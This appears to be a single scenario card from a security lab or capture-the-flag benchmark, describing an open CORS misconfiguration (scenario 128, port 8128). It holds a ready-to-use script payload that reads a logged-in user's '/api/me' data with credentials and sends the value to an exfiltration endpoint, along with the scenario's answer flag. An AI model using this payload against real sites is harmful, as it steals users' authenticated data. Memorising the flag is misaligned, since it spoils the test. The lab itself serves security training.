# Scenario 128 — Open CORS allowing credentialed cross-origin reads

**Port:** 8128 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** API-CORS

Submit URL whose body contains:
`<script>fetch('/api/me',{credentials:'include'}).then(r=>r.json()).then(d=>fetch('/admin/exfil?flag='+d.flag))</script>`

## Flag
`FLAG{36063edef26f6f9272624b3be1737360}`
